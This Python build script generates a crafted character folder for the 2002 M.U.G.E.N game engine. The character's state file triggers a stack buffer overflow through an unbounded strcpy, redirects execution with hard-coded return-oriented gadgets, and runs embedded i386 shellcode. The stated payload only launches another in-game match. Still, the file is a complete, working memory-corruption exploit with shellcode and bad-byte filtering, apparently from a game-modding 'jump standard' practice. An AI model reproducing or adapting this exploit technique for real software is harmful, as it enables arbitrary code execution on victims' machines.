#!/usr/bin/env python3
# build.py -- assemble the "GautamaBoot" folder character.
#
# GautamaBoot is a self-contained folder character for M.U.G.E.N beta
# 2002.04.14 (Linux). Everything lives in one folder, chars/GautamaBoot/:
# the loader (GautamaBoot.def + GautamaBoot.st), the booted fighter
# (Gautama.def + Gautama.sff) and its opponent (2.def), plus the shared 2.sff.
# When the engine loads the character (i.e. when it is selected into a match,
# or named on the quick-versus command line), the engine is redirected to run
# its own quick-versus command line, which starts the match
# "chars/GautamaBoot/Gautama.def vs chars/GautamaBoot/2.def". Nothing on disk
# is changed; the redirect lives entirely in the crafted character.
#
# Mechanism (WinMUGEN "jump standard" / DBOF; see README.md and stub.asm):
#   * The character's state file (GautamaBoot.st) contains a single group
#     header "[Statedef <payload>]". The engine copies the group name with an
#     unbounded strcpy into a 76-byte stack buffer `group` in SCtrlParseState
#     (0x080d1c90), overrunning the saved return address at offset 92.
#   * The saved return address is set to an "add esp,0xc ; ret" gadget that
#     steps past the three reused param slots (tp/elems/expr at 96/100/104) and
#     returns into a "jmp esp" (offset 108); esp then points at offset 112.
#   * Offset 112 (entry) sets ebp as the data base and JMPs *back* to the code
#     body at offset 9 -- so execution runs "from the StateDef number", reached
#     via a JMP, exactly as in the WinMUGEN jump standard. The jump is relative
#     (ASLR-independent) and reclaims offsets 9..91, which the old one-liner
#     wasted on 'A' padding.
#   * The body re-enters the already-running engine's quick-versus flow
#     in-process -- ParseCmdLine + QuickVSSetup + MainLoop(0) on a synthetic
#     "GautamaBoot/Gautama.def GautamaBoot/2.def" command line (both args are
#     explicit paths, so the engine resolves them under chars/) -- so the live
#     Allegro/X11/timer state is reused and no second process is spawned.
#
# The three param slots at 96/100/104 hold a stable zeroed .bss address so the
# pre-return TPGroupSeek(tp,...) fails cleanly (group-count word at tp+0x2c is 0
# -> returns -1) and the "Can't access %s" early-return path reaches our gadget.
#
# The engine is a static, non-PIE i386 build, so all engine addresses are
# fixed; the body is reached ESP-relative, so it does not depend on stack
# layout randomisation. Addresses below are for the unpacked game image
# (sha256 d9444262...c409d1); they are identical on the shipped UPX-packed
# "mugen" once its stub has unpacked the game.
#
# Requires only Python 3. Run:  python3 build.py   -> GautamaBoot/

import os, struct

HERE = os.path.dirname(os.path.abspath(__file__))

# --- engine addresses (fixed; unpacked image 0x08048000..) ----------------
G_ADD_ESP_C_RET = 0x08048c34   # "add esp,0xc ; ret"  (skips the 3 param slots)
G_JMP_ESP       = 0x08232817   # "jmp esp"            (esp -> offset 112)
ZERO_BSS        = 0x082d33a1   # stable all-zero .bss used as a throw-away
                               # TextParser handle so the group lookup fails
                               # cleanly (count @ +0x2c == 0).
# Engine functions the body calls: ParseCmdLine 0x0808ca40,
# QuickVSSetup 0x0809c6f0, MainLoop 0x0809cb60.

# --- region A: the code body (assembled from stub.asm, nasm -f bin) --------
# Lives at group offset 9 and runs with ebp = entry (offset 112) as its data
# base, so the two names are addressed ebp-relative (name1 @ ebp+4,
# name2 @ ebp+0x1c). No 0x00/0x0a/0x0d/0x1a/0x3b bytes.
BODY = bytes.fromhex(
    "31c0"                    # xor eax,eax
    "88451b"                  # mov [ebp+0x1b],al  (NUL after name1)
    "88452d"                  # mov [ebp+0x2d],al  (NUL after name2)
    "8da42460fcffff"          # lea esp,[esp-0x3a0]  (reserve opts BELOW group;
                              #   < 0x393 would overwrite this body mid-call)
    "89e3"                    # mov ebx,esp          (&opts)
    "8d451c50"                # lea eax,[ebp+0x1c] ; push  (argv[2]=&name2)
    "8d450450"                # lea eax,[ebp+0x04] ; push  (argv[1]=&name1)
    "50"                      # push eax             (argv[0]=dummy)
    "89e1"                    # mov ecx,esp          (argv)
    "516a0353"                # push argv ; push 3 ; push &opts
    "b840ca0808ffd083c40c"    # mov eax,ParseCmdLine ; call ; add esp,0xc
    "53b8f0c60908ffd083c404"  # push &opts ; mov eax,QuickVSSetup ; call ; add esp,4
    "31c050b860cb0908ffd0"    # xor eax,eax ; push 0 ; mov eax,MainLoop ; call
    "31db31c0b0fccd80"        # xor ebx,ebx ; xor eax,eax ; exit_group(0)
)
# --- entry: reached by "jmp esp" at offset 112 -----------------------------
ENTRY = bytes.fromhex(
    "89e5"                    # mov ebp,esp   (ebp = data base = offset 112)
    "eb95"                    # jmp -107      (back to the body at offset 9)
)
NAME1 = b"GautamaBoot/Gautama.def"   # p1 / argv[1] -> chars/GautamaBoot/Gautama.def
NAME2 = b"GautamaBoot/2.def"         # p2 / argv[2] -> chars/GautamaBoot/2.def
TERM  = b"X"                  # C-string terminator placeholder -> NUL at runtime

# --- the overflowing group header ------------------------------------------
# Layout inside SCtrlParseState's 76-byte buffer (base = group = esp+0x50):
#   [0..8]    "Statedef "   (required so the group is parsed as a statedef)
#   [9..79]   code body (region A)        <- executed, reached by the back-jump
#   [80..91]  NOP pad up to the hole
#   [92..95]  saved return address  -> add esp,0xc ; ret
#   [96..107] tp / elems / expr slots -> ZERO_BSS  (lookup fails safely)
#   [108..111] jmp esp   (reached after add esp,0xc ; esp -> 112)
#   [112..115] entry: mov ebp,esp ; jmp back to offset 9
#   [116..]   the two names (argv[1], argv[2]) with runtime-NUL terminators
def build_payload():
    p = bytearray()
    p += b"Statedef "                           # 0..8
    assert len(p) == 9, len(p)
    p += BODY                                   # 9..
    p += b"\x90" * (92 - len(p))                # pad region A to the hole
    assert len(p) == 92, len(p)
    p += struct.pack("<I", G_ADD_ESP_C_RET)     # [92]  return address
    p += struct.pack("<I", ZERO_BSS)            # [96]  tp
    p += struct.pack("<I", ZERO_BSS)            # [100] elems
    p += struct.pack("<I", ZERO_BSS)            # [104] expr
    p += struct.pack("<I", G_JMP_ESP)           # [108] jmp esp
    assert len(p) == 112, len(p)
    p += ENTRY                                  # [112..115]
    assert len(p) == 116, len(p)
    ENTRY_OFF = 112
    name1_off = len(p)                          # s_gaut  (argv[1])
    p += NAME1
    term1_off = len(p)                          # NUL after name1
    p += TERM
    name2_off = len(p)                          # s_g2    (argv[2])
    p += NAME2
    term2_off = len(p)                          # NUL after name2
    p += TERM
    # The body addresses the names/terminators ebp-relative (ebp = ENTRY_OFF);
    # keep those hardcoded displacements in step with the actual string layout.
    assert name1_off - ENTRY_OFF == 0x04, name1_off      # lea eax,[ebp+0x04]
    assert term1_off - ENTRY_OFF == 0x1b, term1_off      # mov [ebp+0x1b],al
    assert name2_off - ENTRY_OFF == 0x1c, name2_off      # lea eax,[ebp+0x1c]
    assert term2_off - ENTRY_OFF == 0x2d, term2_off      # mov [ebp+0x2d],al
    forbidden = {0x00, 0x0a, 0x0d, 0x1a, 0x3b}   # strcpy / line / comment stops
    bad = [i for i, b in enumerate(p) if b in forbidden]
    assert not bad, "forbidden byte(s) in payload at %r" % bad
    return b"[" + bytes(p) + b"]\n"

def main():
    st = build_payload()
    def skel(name):
        return open(os.path.join(HERE, "skeleton", name), "rb").read()
    # Emit a ready-to-install, SELF-CONTAINED *folder* character:
    # chars/GautamaBoot/. Everything the redirect needs lives in this one
    # folder -- the loader (GautamaBoot.def + the generated GautamaBoot.st),
    # the booted fighter (Gautama.def + Gautama.sff) and its opponent (2.def),
    # plus the shared 2.sff (GautamaBoot.def and 2.def both use it). Every .def
    # references its own files by basename, so no path rewriting is needed, and
    # the redirect's argv paths "GautamaBoot/Gautama.def"/"GautamaBoot/2.def"
    # resolve under chars/. A folder char parses the state file through the same
    # code path (SCtrlParseState) as a zip char, so the overflow is identical.
    out = os.path.join(HERE, "GautamaBoot")
    os.makedirs(out, exist_ok=True)
    files = {
        "GautamaBoot.def": skel("GautamaBoot.def"),  # loader char
        "GautamaBoot.st":  st,                        # the crafted state file
        "2.sff":           skel("2.sff"),             # shared sprite
        "Gautama.def":     skel("Gautama.def"),       # booted fighter (p1)
        "Gautama.sff":     skel("Gautama.sff"),       #   its sprites
        "2.def":           skel("2.def"),             # opponent (p2)
    }
    for name, data in files.items():
        open(os.path.join(out, name), "wb").write(data)
    print("wrote self-contained folder char", out,
          "(%d files); GautamaBoot.st = %d bytes" % (len(files), len(st)))

if __name__ == "__main__":
    main()
